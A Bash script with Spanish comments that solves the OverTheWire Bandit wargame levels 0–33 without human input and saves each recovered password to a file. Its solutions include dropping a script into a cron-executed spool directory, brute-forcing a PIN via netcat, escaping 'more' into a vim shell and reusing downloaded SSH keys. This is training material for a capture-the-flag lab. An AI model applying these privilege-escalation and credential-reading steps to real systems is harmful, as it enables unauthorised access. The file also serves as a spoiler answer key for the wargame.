#!/bin/bash
# Author: ramarak

# Colores ANSI
BLUE='\033[0;34m'
GREEN='\033[0;32m'
GRAY='\033[0;90m'
NC='\033[0m' # Reset (No Color) para que el color no se "derrame" al resto de tu terminal

# =============================================

hst="bandit.labs.overthewire.org"
prt="2220"
out_file="bandit_passwords.txt"

# Limpia el archivo al iniciar para no duplicar líneas en cada ejecución
: > "$out_file"

run_bandit() {
    local level="$1"
    local pass="$2"
    local cmd="$3"

    sshpass -p "$pass" ssh -q -o StrictHostKeyChecking=no -o LogLevel=QUIET -p "$prt" "bandit${level}@${hst}" "$cmd" | tr -d '\r\n'
}

save_pass() {
    local level="$1"
    local pass="$2"

    if [[ -n "$pass" ]]; then
        echo "bandit${level}:${pass}" >> "$out_file"
    fi
}

# ===== Nivel 0 -> 1 =====
echo -e "${BLUE}[*] Resolviendo bandit0...${NC}"
pw0="bandit0"
pw1=$(run_bandit 0 "$pw0" "cat readme | tail -n 2 | awk 'NF {print \$NF}'")
echo -e "[+] ${GRAY}Pass bandit1: ${GREEN}$pw1${NC}"
save_pass 1 "$pw1"

# ===== Nivel 1 -> 2 =====
echo -e "${BLUE}[*] Resolviendo bandit1...${NC}"
pw2=$(run_bandit 1 "$pw1" "cat \$(pwd)/-")
echo -e "[+] ${GRAY}Pass bandit2: ${GREEN}$pw2${NC}"
save_pass 2 "$pw2"

# ===== Nivel 2 -> 3 =====
echo -e "${BLUE}[*] Resolviendo bandit2...${NC}"
pw3=$(run_bandit 2 "$pw2" "cat \$(pwd)/*")
echo -e "[+] ${GRAY}pass bandit3: ${GREEN}$pw3${NC}"
save_pass 3 "$pw3"

# ===== Nivel 3 -> 4 =====
echo -e "${BLUE}[*] Resolviendo bandit3...${NC}"
pw4=$(run_bandit 3 "$pw3" "cat inhere/...Hiding-From-You")
echo -e "[+] ${GRAY}pass bandit4: ${GREEN}$pw4${NC}"
save_pass 4 "$pw4"

# ===== Nivel 4 -> 5 ====
echo -e "${BLUE}[*] Resolviendo bandit4...${NC}"
pw5=$(run_bandit 4 "$pw4" "file inhere/* | grep 'ASCII' | cut -d: -f1 | xargs cat")
echo -e "[+] ${GRAY}pass bandit5: ${GREEN}$pw5${NC}"
save_pass 5 "$pw5"

# ===== Nivel 5 -> 6 =====
echo -e "${BLUE}[*] Resolviendo bandit5...${NC}"
pw6=$(run_bandit 5 "$pw5" "find inhere/ -type f -size 1033c ! -executable | xargs cat | awk '{print $1}' | xargs")
echo -e "[+] ${GRAY}pass bandit6: ${GREEN}$pw6${NC}"
save_pass 6 "$pw6"

# ===== Nivel 6 -> 7 =====
echo -e "${BLUE}[*] Resolviendo bandit6...${NC}"
pw7=$(run_bandit 6 "$pw6" "find / -user bandit7 -group bandit6 -size 33c 2>/dev/null | xargs cat")
echo -e "[+] ${GRAY}pass bandit7: ${GREEN}$pw7${NC}"
save_pass 7 "$pw7"

# ===== Nivel 7 -> 8 =====
echo -e "${BLUE}[*] Resolviendo bandit7...${NC}"
pw8=$(run_bandit 7 "$pw7" "grep \"millionth\" data.txt | awk 'NF {print \$NF}'")
echo -e "[+] ${GRAY}pass bandit8: ${GREEN}$pw8${NC}"
save_pass 8 "$pw8"

# ===== Nivel 8 -> 9 =====
echo -e "${BLUE}[*] Resolviendo bandit8...${NC}"
pw9=$(run_bandit 8 "$pw8" "cat data.txt | sort | uniq -u")
echo -e "[+] ${GRAY}pass bandit9: ${GREEN}$pw9${NC}"
save_pass 9 "$pw9"

# ===== Nivel 9 -> 10 =====
echo -e "${BLUE}[*] Resolviendo bandit9...${NC}"
pw10=$(run_bandit 9 "$pw9" "strings data.txt | grep '^====' | tail -n 1 | awk 'NF {print \$NF}'")
echo -e "[+] ${GRAY}pass bandit10: ${GREEN}$pw10${NC}"
save_pass 10 "$pw10"

# ===== Nivel 10 -> 11 =====
echo -e "${BLUE}[*] Resolviendo bandit10...${NC}"
pw11=$(run_bandit 10 "$pw10" "cat data.txt | base64 -d | awk '{print \$4}'")
echo -e "[+] ${GRAY}pass bandit11: ${GREEN}$pw11${NC}"
save_pass 11 "$pw11"

# ===== Nivel 11 -> 12 =====
echo -e "${BLUE}[*] Resolviendo bandit11...${NC}"
pw12=$(run_bandit 11 "$pw11" "cat data.txt | tr '[G-ZA-Fg-za-f]' '[T-ZA-St-za-s]' | awk 'NF{print \$NF}'")
echo -e "[+] ${GRAY}pass bandit12: ${GREEN}$pw12${NC}"
save_pass 12 "$pw12"

# =====================================================
solve_bandit12() {
    local pass="$1"
    local tmp_dir
    tmp_dir=$(mktemp -d)

    (
        cd "$tmp_dir" || exit 1

        sshpass -p "$pass" ssh -q -o StrictHostKeyChecking=no -o LogLevel=QUIET -p "$prt" "bandit12@${hst}" "cat data.txt" | xxd -r > content.gzip

        local name_decompressed
        name_decompressed=$(7z l content.gzip | grep "Name" -A 2 | tail -n 1 | awk 'NF {print $NF}')
        7z x -y content.gzip > /dev/null 2>&1

        while [ -n "$name_decompressed" ]; do
            7z l "$name_decompressed" > /dev/null 2>&1
            if [ $? -eq 0 ]; then
                local decompressed_next
                decompressed_next=$(7z l "$name_decompressed" | grep "Name" -A 2 | tail -n 1 | awk 'NF {print $NF}')
                7z x -y "$name_decompressed" > /dev/null 2>&1 && name_decompressed="$decompressed_next"
            else
                awk 'NF {print $NF}' "$name_decompressed" | tr -d '\r\n'
                break
            fi
        done
    )

    rm -rf "$tmp_dir"
}

# ===== Nivel 12 -> 13 =====
echo -e "${BLUE}[*] Resolviendo bandit12...${NC}"
pw13=$(solve_bandit12 "$pw12")
echo -e "[+] ${GRAY}pass bandit13: ${GREEN}$pw13${NC}"
save_pass 13 "$pw13"

# ====================================================
solve_bandit13() {
    local pass="$1"
    local tmp_dir
    tmp_dir=$(mktemp -d)
    local key_file="${tmp_dir}/sshkey.private"

    # 1. Descarga sshkey.private usando la contraseña de bandit13
    sshpass -p "$pass" ssh -q \
        -o StrictHostKeyChecking=no \
        -o LogLevel=QUIET \
        -p "$prt" "bandit13@${hst}" "cat sshkey.private" > "$key_file"

    # 2. Permisos estrictos obligatorios para SSH
    chmod 600 "$key_file"

    # 3. Conecta directamente a bandit14 con la llave y lee la contraseña
    ssh -q \
        -o StrictHostKeyChecking=no \
        -o LogLevel=QUIET \
        -i "$key_file" \
        -p "$prt" "bandit14@${hst}" "cat /etc/bandit_pass/bandit14" | tr -d '\r\n'

    # 4. Borra la carpeta temporal y la llave
    rm -rf "$tmp_dir"
}

# ===== Nivel 13 -> 14 =====
echo -e "${BLUE}[*] Resolviendo bandit13...${NC}"
pw14=$(solve_bandit13 "$pw13")
echo -e "[+] ${GRAY}pass bandit14: ${GREEN}$pw14${NC}"
save_pass 14 "$pw14"

# ===== Nivel 14 -> 15 =====
echo -e "${BLUE}[*] Resolviendo bandit14...${NC}"
pw15=$(run_bandit 14 "$pw14" "cat /etc/bandit_pass/bandit14 | nc localhost 30000 | tail -n 2")
echo -e "[+] ${GRAY}pass bandit15: ${GREEN}$pw15${NC}"
save_pass 15 "$pw15"

# ===== Nivel 15 -> 16 =====
echo -e "${BLUE}[*] Resolviendo bandit15...${NC}"
pw16=$(run_bandit 15 "$pw15" "echo '$pw15' | openssl s_client -quiet -connect localhost:30001 2>/dev/null | tail -n 2")
echo -e "[+] ${GRAY}pass bandit16: ${GREEN}$pw16${NC}"
save_pass 16 "$pw16"

solve_bandit16() {
    local pass="$1"
    local tmp_dir
    tmp_dir=$(mktemp -d)
    local key_file="${tmp_dir}/id_rsa_bandit17"

    for port in 31790 31518; do
        sshpass -p "$pass" ssh -q -o StrictHostKeyChecking=no -o LogLevel=QUIET -p "$prt" "bandit16@${hst}" "echo '$pass' | openssl s_client -quiet -ign_eof -connect 127.0.0.1:${port} 2>/dev/null" | sed -n '/-----BEGIN.*PRIVATE KEY-----/,/-----END.*PRIVATE KEY-----/p' > "$key_file"

        if [[ -s "$key_file" ]]; then
            break
        fi
    done

    if [[ ! -s "$key_file" ]]; then
        rm -rf "$tmp_dir"
        return 1
    fi

    chmod 600 "$key_file"

    ssh -q -o StrictHostKeyChecking=no -o LogLevel=QUIET -o BatchMode=yes -i "$key_file" -p "$prt" "bandit17@${hst}" "cat /etc/bandit_pass/bandit17" | tr -d '\r\n'

    rm -rf "$tmp_dir"
}

# ===== Nivel 16 -> 17 =====
echo -e "${BLUE}[*] Resolviendo bandit16...${NC}"
pw17=$(solve_bandit16 "$pw16")
echo -e "[+] ${GRAY}pass bandit17: ${GREEN}$pw17${NC}"
save_pass 17 "$pw17"

# ===== Nivel 17 -> 18 =====
echo -e "${BLUE}[*] Resolviendo bandit17...${NC}"
pw18=$(run_bandit 17 "$pw17" "diff passwords.old passwords.new | tail -n 1 | awk 'NF{print \$NF}'")
echo -e "[+] ${GRAY}pass bandit18: ${GREEN}$pw18${NC}"
save_pass 18 "$pw18"

# ===== Nivel 18 -> 19 =====
echo -e "${BLUE}[*] Resolviendo bandit18...${NC}"
pw19=$(run_bandit 18 "$pw18" "cat readme")
echo -e "[+] ${GRAY}pass bandit19: ${GREEN}$pw19${NC}"
save_pass 19 "$pw19"

# ===== Nivel 19 -> 20 =====
echo -e "${BLUE}[*] Resolviendo bandit19...${NC}"
pw20=$(run_bandit 19 "$pw19" "./bandit20-do cat /etc/bandit_pass/bandit20")
echo -e "[+] ${GRAY}pass bandit20: ${GREEN}$pw20${NC}"
save_pass 20 "$pw20"

# ===== Nivel 20 -> 21 =====
echo -e "${BLUE}[*] Resolviendo bandit20...${NC}"
pw21=$(run_bandit 20 "$pw20" "tmpf=\$(mktemp); (echo '$pw20'; sleep 1) | nc -l -p 12345 > \"\$tmpf\" 2>/dev/null & sleep 0.5; ./suconnect 12345 >/dev/null 2>&1; wait; tail -n 1 \"\$tmpf\"; rm -f \"\$tmpf\"")
echo -e "[+] ${GRAY}pass bandit21: ${GREEN}$pw21${NC}"
save_pass 21 "$pw21"

# ===== Nivel 21 -> 22 =====
echo -e "${BLUE}[*] Resolviendo bandit21...${NC}"
pw22=$(run_bandit 21 "$pw21" "cat /tmp/t7O6lds9S0RqQh9aMcz6ShpAoZKF7fgv")
echo -e "[+] ${GRAY}pass bandit22: ${GREEN}$pw22${NC}"
save_pass 22 "$pw22"

# ===== Nivel 22 -> 23 =====
echo -e "${BLUE}[*] Resolviendo bandit22...${NC}"
pw23=$(run_bandit 22 "$pw22" "cat /tmp/8ca319486bfbbc3663ea0fbe81326349")
echo -e "[+] ${GRAY}pass bandit23 ${GREEN}$pw23${NC}"
save_pass 23 "$pw23"

#====================================================
solve_bandit23() {
    local pass="$1"

    sshpass -p "$pass" ssh -q -o StrictHostKeyChecking=no -o LogLevel=QUIET \
        -p "$prt" "bandit23@${hst}" '
            tmp_dir=$(mktemp -d)
            chmod 777 "$tmp_dir"

            cat << EOF > "${tmp_dir}/script.sh"
#!/bin/bash
cat /etc/bandit_pass/bandit24 > ${tmp_dir}/pw24.txt
EOF
            chmod 777 "${tmp_dir}/script.sh"
            cp "${tmp_dir}/script.sh" /var/spool/bandit24/foo/

            # Espera hasta 70s revisando cada 2s si ya se creó pw24.txt
            for i in $(seq 1 35); do
                if [[ -s "${tmp_dir}/pw24.txt" ]]; then
                    cat "${tmp_dir}/pw24.txt"
                    break
                fi
                sleep 2
            done

            rm -rf "$tmp_dir"
        ' | tr -d '\r\n'
}

# ===== Nivel 23 -> 24 =====
echo -e "${BLUE}[*] Resolviendo bandit23 (esperando cronjob, hasta 60s)...${NC}"
pw24=$(solve_bandit23 "$pw23")
echo -e "[+] ${GRAY}pass bandit24: ${GREEN}$pw24${NC}"
save_pass 24 "$pw24"

# ====================================================
solve_bandit24() {
    local pass="$1"

    sshpass -p "$pass" ssh -q -o StrictHostKeyChecking=no -o LogLevel=QUIET \
        -p "$prt" "bandit24@${hst}" "
            tmp_dir=\$(mktemp -d)
            cd \"\$tmp_dir\" || exit 1

            for i in {0000..9999}; do
                echo \"${pass} \$i\"
            done > dictionary.txt

            cat dictionary.txt | nc localhost 30002 | grep -v -E 'Wrong|Please' | tail -n 2 | awk 'NF{print \$NF}'

            rm -rf \"\$tmp_dir\"
        " | tr -d '\r\n'
}

# ===== Nivel 24 -> 25 =====
echo -e "${BLUE}[*] Resolviendo bandit24...${NC}"
pw25=$(solve_bandit24 "$pw24")
echo -e "[+] ${GRAY}pass bandit25: ${GREEN}$pw25${NC}"
save_pass 25 "$pw25"

# ====================================================
solve_bandit25() {
    local pass="$1"
    local tmp_dir
    tmp_dir=$(mktemp -d)
    local key_file="${tmp_dir}/bandit26.sshkey"

    # 1. Descarga la llave bandit26.sshkey desde bandit25
    sshpass -p "$pass" ssh -q \
        -o StrictHostKeyChecking=no \
        -o LogLevel=QUIET \
        -p "$prt" "bandit25@${hst}" "cat bandit26.sshkey" > "$key_file"

    chmod 600 "$key_file"

    # 2. Usa python3 para crear un pseudo-TTY de 3 líneas de alto,
    #    disparar 'more', pulsar 'v' (vim) y leer /etc/bandit_pass/bandit26
    python3 -c "
import pty, os, select, time, fcntl, termios, struct, sys

key_file = '$key_file'
cmd = ['ssh', '-q', '-o', 'StrictHostKeyChecking=no', '-o', 'LogLevel=QUIET', '-tt', '-i', key_file, '-p', '$prt', 'bandit26@${hst}']

pid, fd = pty.fork()
if pid == 0:
    os.execvp(cmd[0], cmd)
else:
    # Fuerza tamaño de terminal de 3 filas x 80 columnas
    winsize = struct.pack('HHHH', 3, 80, 0, 0)
    fcntl.ioctl(fd, termios.TIOCSWINSZ, winsize)

    output = b''
    sent_v = False
    sent_cmd = False
    start = time.time()

    while time.time() - start < 12:
        r, _, _ = select.select([fd], [], [], 0.2)
        if r:
            try:
                data = os.read(fd, 4096)
                if not data:
                    break
                output += data
            except OSError:
                break

            # Cuando more se pausa, mandamos 'v' para abrir vim
            if not sent_v and (b'More' in output or b'--' in output or time.time() - start > 1.5):
                os.write(fd, b'v')
                sent_v = True
                time.sleep(0.5)
            # Dentro de vim, mandamos :!cat /etc/bandit_pass/bandit26
            elif sent_v and not sent_cmd:
                os.write(fd, b':set shell=/bin/bash\r:!cat /etc/bandit_pass/bandit26\r')
                sent_cmd = True
                time.sleep(0.8)
                os.write(fd, b'\r:q!\r')

    text = output.decode(errors='ignore')
    # Extrae la contraseña de 32 caracteres alfanuméricos
    import re
    matches = re.findall(r'\b[A-Za-z0-9]{32}\b', text)
    if matches:
        print(matches[-1], end='')
" | tr -d '\r\n'

    rm -rf "$tmp_dir"
}

# ===== Nivel 25 -> 26 =====
echo -e "${BLUE}[*] Resolviendo bandit25...${NC}"
pw26=$(solve_bandit25 "$pw25")
echo -e "[+] ${GRAY}pass bandit26: ${GREEN}$pw26${NC}"
save_pass 26 "$pw26"

# ====================================================
solve_bandit26() {
    local pass="$1"

    python3 -c "
import pty, os, select, time, fcntl, termios, struct, re

cmd = [
    'sshpass', '-p', '$pass',
    'ssh', '-q', '-o', 'StrictHostKeyChecking=no', '-o', 'LogLevel=QUIET',
    '-tt', '-p', '$prt', 'bandit26@${hst}'
]

pid, fd = pty.fork()
if pid == 0:
    os.execvp(cmd[0], cmd)
else:
    # Fuerza terminal de 3 filas x 80 columnas para pausar 'more'
    winsize = struct.pack('HHHH', 3, 80, 0, 0)
    fcntl.ioctl(fd, termios.TIOCSWINSZ, winsize)

    output = b''
    sent_v = False
    sent_cmd = False
    start = time.time()

    while time.time() - start < 15:
        r, _, _ = select.select([fd], [], [], 0.2)
        if r:
            try:
                data = os.read(fd, 4096)
                if not data:
                    break
                output += data
            except OSError:
                break

            # 1. Cuando 'more' se pausa, pulsa 'v' para abrir vim
            if not sent_v and (b'More' in output or b'--' in output or time.time() - start > 1.5):
                os.write(fd, b'v')
                sent_v = True
                time.sleep(0.6)
            # 2. En vim, cambia shell a bash y ejecuta ./bandit27-do
            elif sent_v and not sent_cmd:
                os.write(fd, b':set shell=/bin/bash\r:!./bandit27-do cat /etc/bandit_pass/bandit27\r')
                sent_cmd = True
                time.sleep(1.0)
                os.write(fd, b'\r:q!\r')

    text = output.decode(errors='ignore')
    matches = re.findall(r'\b[A-Za-z0-9]{32}\b', text)
    if matches:
        print(matches[-1], end='')
" | tr -d '\r\n'
}

# ===== Nivel 26 -> 27 =====
echo -e "${BLUE}[*] Resolviendo bandit26...${NC}"
pw27=$(solve_bandit26 "$pw26")
echo -e "[+] ${GRAY}pass bandit27: ${GREEN}$pw27${NC}"
save_pass 27 "$pw27"

solve_bandit27() {
    local pass="$1"
    local tmp_dir
    tmp_dir=$(mktemp -d)

    GIT_SSH_COMMAND="sshpass -p '$pass' ssh -o StrictHostKeyChecking=no -o LogLevel=QUIET" git clone -q "ssh://bandit27-git@${hst}:${prt}/home/bandit27-git/repo" "${tmp_dir}/repo" 2>/dev/null

    if [[ -f "${tmp_dir}/repo/README" ]]; then
        awk 'NF {print $NF}' "${tmp_dir}/repo/README" | tail -n 1 | tr -d '\r\n'
    fi

    rm -rf "$tmp_dir"
}

# ===== Nivel 27 -> 28 =====
echo -e "${BLUE}[*] Resolviendo bandit27...${NC}"
pw28=$(solve_bandit27 "$pw27")
echo -e "[+] ${GRAY}pass bandit28: ${GREEN}$pw28${NC}"
save_pass 28 "$pw28"

# ====================================================
solve_bandit28() {
    local pass="$1"
    local tmp_dir
    tmp_dir=$(mktemp -d)

    GIT_SSH_COMMAND="sshpass -p '$pass' ssh -o StrictHostKeyChecking=no -o LogLevel=QUIET" git clone -q "ssh://bandit28-git@${hst}:${prt}/home/bandit28-git/repo" "${tmp_dir}/repo" 2>/dev/null

    if [[ -d "${tmp_dir}/repo" ]]; then
        git -C "${tmp_dir}/repo" log -p | grep -F "+- password: " | head -n 2 | tail -n 1 | awk 'NF{print $NF}' | tr -d '\r\n'
    fi

    rm -rf "$tmp_dir"
}

# ===== Nivel 28 -> 29 =====
echo -e "${BLUE}[*] Resolviendo bandit28...${NC}"
pw29=$(solve_bandit28 "$pw28")
echo -e "[+] ${GRAY}pass bandit29: ${GREEN}$pw29${NC}"
save_pass 29 "$pw29"

# ====================================================
solve_bandit29() {
    local pass="$1"
    local tmp_dir
    tmp_dir=$(mktemp -d)

    GIT_SSH_COMMAND="sshpass -p '$pass' ssh -o StrictHostKeyChecking=no -o LogLevel=QUIET" \
        git clone -q "ssh://bandit29-git@${hst}:${prt}/home/bandit29-git/repo" "${tmp_dir}/repo" 2>/dev/null

    if [[ -d "${tmp_dir}/repo" ]]; then
        git -C "${tmp_dir}/repo" checkout -q dev
        grep "^- password: " "${tmp_dir}/repo/README.md" | awk 'NF{print $NF}' | tr -d '\r\n'
    fi

    rm -rf "$tmp_dir"
}

# ===== Nivel 29 -> 30 =====
echo -e "${BLUE}[*] Resolviendo bandit29...${NC}"
pw30=$(solve_bandit29 "$pw29")
echo -e "[+] ${GRAY}pass bandit30: ${GREEN}$pw30${NC}"
save_pass 30 "$pw30"

# ====================================================
solve_bandit30() {
  local pass="$1"
  local tmp_dir
  tmp_dir=$(mktemp -d)

  GIT_SSH_COMMAND="sshpass -p '$pass' ssh -o StrictHostKeyChecking=no -o LogLevel=QUIET" git clone -q "ssh://bandit30-git@${hst}:${prt}/home/bandit30-git/repo" "${tmp_dir}/repo" 2>/dev/null

  if [[ -d "${tmp_dir}/repo" ]]; then
    git -C "${tmp_dir}/repo" show secret | tr -d '\r\n'
  fi
  
  rm -rf "$tmp_dir"
}

# ===== Nivel 30 -> 31 =====
echo -e "${BLUE}[*] Resolviendo bandit30...${NC}"
pw31=$(solve_bandit30 "$pw30")
echo -e "[+] ${GRAY}pass bandit31: ${GREEN}$pw31${NC}"
save_pass 31 "$pw31"

# ====================================================
solve_bandit31() {
    local pass="$1"
    local tmp_dir
    tmp_dir=$(mktemp -d)

    GIT_SSH_COMMAND="sshpass -p '$pass' ssh -o StrictHostKeyChecking=no -o LogLevel=QUIET" git clone -q "ssh://bandit31-git@${hst}:${prt}/home/bandit31-git/repo" "${tmp_dir}/repo" 2>/dev/null

    if [[ -d "${tmp_dir}/repo" ]]; then
        echo "May I come in?" > "${tmp_dir}/repo/key.txt"
        git -C "${tmp_dir}/repo" config user.name "a"
        git -C "${tmp_dir}/repo" config user.email "a@a"
        git -C "${tmp_dir}/repo" add -f key.txt
        git -C "${tmp_dir}/repo" commit -q -m "add key.txt"

        GIT_SSH_COMMAND="sshpass -p '$pass' ssh -o StrictHostKeyChecking=no -o LogLevel=QUIET" git -C "${tmp_dir}/repo" push -u origin master 2>&1 | grep -oE '[A-Za-z0-9]{32}' | tail -n 1 | tr -d '\r\n'
    fi

    rm -rf "$tmp_dir"
}

# ===== Nivel 31 -> 32 =====
echo -e "${BLUE}[*] Resolviendo bandit31...${NC}"
pw32=$(solve_bandit31 "$pw31")
echo -e "[+] ${GRAY}pass bandit32: ${GREEN}$pw32${NC}"
save_pass 32 "$pw32"

# ====================================================
solve_bandit32() {
    local pass="$1"

    timeout 8 sshpass -p "$pass" ssh -q \
        -o StrictHostKeyChecking=no \
        -o LogLevel=QUIET \
        -tt -p "$prt" "bandit32@${hst}" <<'EOF' 2>&1 | grep -oE '[A-Za-z0-9]{32}' | tail -n 1 | tr -d '\r\n'
$0
cat /etc/bandit_pass/bandit33
exit
exit
EOF
}

# ===== Nivel 32 -> 33 =====
echo -e "${BLUE}[*] Resolviendo bandit32...${NC}"
pw33=$(solve_bandit32 "$pw32")
echo -e "[+] ${GRAY}pass bandit33: ${GREEN}$pw33${NC}"
save_pass 33 "$pw33"

# ===== Nivel 33 -> 34 =====
echo -e "${BLUE}[*] Resolviendo bandit33...${NC}"
final_message=$(run_bandit 33 "$pw33" "cat README.txt")
echo -e "[+] ${GRAY}The final message is:\n\n ${GREEN}$final_message${NC}"
save_pass 34 "$final_message"
